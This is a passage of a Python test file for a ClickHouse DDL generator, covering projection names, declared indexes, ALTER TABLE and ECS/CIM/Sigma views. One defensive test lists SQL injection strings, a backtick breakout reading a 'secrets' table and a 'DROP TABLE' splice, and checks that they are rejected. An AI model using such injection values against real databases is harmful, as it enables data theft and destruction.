    """A projection name follows the index-name rule: bare when safe, quoted otherwise."""

    def test_a_dotted_projection_column_quotes_the_projection_name(self, gen: DDLGenerator):
        cols = [_col(name="event.created", type="datetime")]
        ddl = gen.generate_create_table("t", cols, DDLConfig(projection_order_by="event.created"))
        projection_lines = [line for line in ddl.splitlines() if "PROJECTION" in line]
        assert projection_lines == [
            "    PROJECTION `event.created_optimized` (SELECT * ORDER BY `event.created`)"
        ]

    def test_a_plain_projection_column_keeps_its_line_byte_for_byte(self, gen: DDLGenerator):
        cols = [_col(name="seen_at", type="datetime")]
        ddl = gen.generate_create_table("t", cols, DDLConfig(projection_order_by="seen_at"))
        projection_lines = [line for line in ddl.splitlines() if "PROJECTION" in line]
        assert projection_lines == [
            "    PROJECTION seen_at_optimized (SELECT * ORDER BY `seen_at`)"
        ]

    def test_a_projection_name_that_cannot_be_quoted_safely_is_refused(self, gen: DDLGenerator):
        cols = [_col(name="a`b", type="datetime")]
        with pytest.raises(DDLGenerationError, match="unsafe column name"):
            gen.generate_create_table("t", cols, DDLConfig(projection_order_by="a`b"))


class TestDeclaredIndexes:
    """A column carrying its own index shape, which no use_case template expresses."""

    def test_the_declared_index_is_emitted_verbatim(self, gen: DDLGenerator):
        cols = [
            _col(
                name="_raw",
                type="text",
                use_case="substring_search",
                index="text(tokenizer = 'default') GRANULARITY 64",
            )
        ]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx__raw` `_raw` TYPE text(tokenizer = 'default') GRANULARITY 64" in ddl

    def test_the_declared_index_wins_over_the_use_case_template(self, gen: DDLGenerator):
        cols = [
            _col(
                name="_raw",
                type="text",
                use_case="substring_search",
                index="text(tokenizer = 'default') GRANULARITY 64",
            )
        ]
        ddl = gen.generate_create_table("t", cols)
        assert "ngrams(3)" not in ddl

    def test_a_declared_index_reaches_the_alter_as_well(self, gen: DDLGenerator):
        col = _col(
            name="_raw",
            type="text",
            use_case="substring_search",
            index="text(tokenizer = 'default') GRANULARITY 64",
        )
        statements = gen.generate_alter_add_indexes("filebeat", col)
        assert "TYPE text(tokenizer = 'default') GRANULARITY 64" in statements[0]

    def test_a_column_declaring_no_index_still_takes_the_template(self, gen: DDLGenerator):
        cols = [_col(name="body", type="text", use_case="substring_search")]
        ddl = gen.generate_create_table("t", cols)
        assert "INDEX `idx_body` `body` TYPE text(tokenizer=ngrams(3)) GRANULARITY 1" in ddl


class TestCommonHeaderIndexFidelity:
    """The rendered header has to match the dfe-schemas YAML it is rendered from."""

    def test_the_raw_index_is_the_one_the_common_header_declares(self, gen: DDLGenerator):
        """The header gives `_raw` a use_case and no index, so its use_case template is rendered.

        Both are read rather than restated here: a tokenizer named in this file is
        one that goes stale the next time ClickHouse retires one.
        """
        from dfe_engine.schema.schema_ddl import table_ddl
        from dfe_engine.schema.schema_loader import SchemaLoader

        columns = SchemaLoader.load_profile(profile_name="timeseries")
        raw = next(c for c in columns if c.name == "_raw")
        assert raw.index is None, "the common header declares a _raw index of its own"
        assert raw.use_case, "the common header declares no _raw use_case"

        ddl = gen.generate_create_table("t", columns)
        (spec,) = table_ddl().catalogue.specs(raw.use_case, cardinality=raw.declared_cardinality)
        assert spec.render(name="`idx__raw`", column="`_raw`") in ddl


# -- ALTER TABLE -----------------------------------------------------


class TestAlterTable:
    def test_add_column(self, gen: DDLGenerator):
        col = _col(name="new_field", type="string", use_case="dimension")
        ddl = gen.generate_alter_add_column("filebeat", col)
        assert "ALTER TABLE `{db}`.`filebeat` ADD COLUMN IF NOT EXISTS" in ddl
        assert "`new_field` Nullable(String)" in ddl


# -- Standard Views (generic) -----------------------------------------


class TestGenerateView:
    def test_generic_view_with_suffix(self, gen: DDLGenerator):
        mappings = {"source.ip": "source_ip", "user.name": "user_name"}
        ddl = gen.generate_view("syslog", mappings, "ecs")
        assert "CREATE OR REPLACE VIEW `{db}`.`syslog_ecs` AS" in ddl
        assert "`source_ip` AS `source.ip`" in ddl
        assert "`user_name` AS `user.name`" in ddl
        assert "FROM `{db}`.`syslog`" in ddl

    def test_cim_suffix(self, gen: DDLGenerator):
        ddl = gen.generate_view("t", {"src_ip": "source_ip"}, "cim")
        assert "t_cim" in ddl

    def test_sigma_via_generic(self, gen: DDLGenerator):
        """generate_view with suffix='sigma' matches generate_sigma_view output."""
        mappings = {"EventID": "event_id"}
        via_generic = gen.generate_view("t", mappings, "sigma")
        via_sigma = gen.generate_sigma_view("t", mappings)
        assert via_generic == via_sigma

    def test_unsafe_mapping_identifiers_rejected(self, gen: DDLGenerator):
        """A backtick/control char in a mapping cannot splice SQL into the view.

        custom_mappings are settable by a source_write user - the sink must
        refuse identifiers that would break out of backtick quoting.
        """
        from dfe_engine.schema.schema_ddl import DDLGenerationError

        hostile = [
            {"User": "x` , (SELECT * FROM secrets) AS `y"},  # quote breakout
            {"User`; DROP TABLE t; --": "user_name"},  # hostile standard field
            {"User": "col name"},  # whitespace
            {"User": ""},  # empty
        ]
        for mappings in hostile:
            with pytest.raises(DDLGenerationError):
                gen.generate_view("t", mappings, "sigma")


# -- Sigma View ------------------------------------------------------


class TestSigmaView:
    def test_basic_sigma_view(self, gen: DDLGenerator):
        mappings = {
            "SourceIP": "source_ip",
            "User": "user_name",
            "EventID": "event_id",
        }
        ddl = gen.generate_sigma_view("windows-audit", mappings)
        assert "CREATE OR REPLACE VIEW `{db}`.`windows-audit_sigma` AS" in ddl
        assert "`event_id` AS `EventID`" in ddl
        assert "`source_ip` AS `SourceIP`" in ddl
        assert "`user_name` AS `User`" in ddl
        assert "FROM `{db}`.`windows-audit`" in ddl

    def test_sigma_view_includes_star(self, gen: DDLGenerator):
        ddl = gen.generate_sigma_view("t", {"X": "x"})
        assert "*" in ddl

    def test_sigma_view_empty_mappings(self, gen: DDLGenerator):
        ddl = gen.generate_sigma_view("t", {})
        assert "SELECT\n    *" in ddl

    def test_sigma_view_custom_db(self, gen: DDLGenerator):
        cfg = DDLConfig(db="mydb")
        ddl = gen.generate_sigma_view("t", {"X": "x"}, cfg)
        assert "`mydb`.`t_sigma`" in ddl
        assert "FROM `mydb`.`t`" in ddl


# -- DDLConfig -------------------------------------------------------


class TestDDLConfig:
    def test_defaults(self):
        cfg = DDLConfig()
        assert cfg.db == "{db}"
        assert cfg.engine == "MergeTree"
        assert cfg.ttl_days is None
        assert cfg.ttl_columns == ["_timestamp_load"]
        assert cfg.partition_column == "_timestamp_load"
        assert cfg.partition_granularity == "day"
        assert cfg.index_granularity == 2048
        assert cfg.ttl_only_drop_parts is True
        assert cfg.schema_version is None

    def test_custom_config(self):
        cfg = DDLConfig(
            db="analytics",
            engine="SummingMergeTree",
            ttl_days=365,
            profile_name="minimal",
        )
        assert cfg.db == "analytics"
        assert cfg.engine == "SummingMergeTree"
        assert cfg.ttl_days == 365
        assert cfg.profile_name == "minimal"
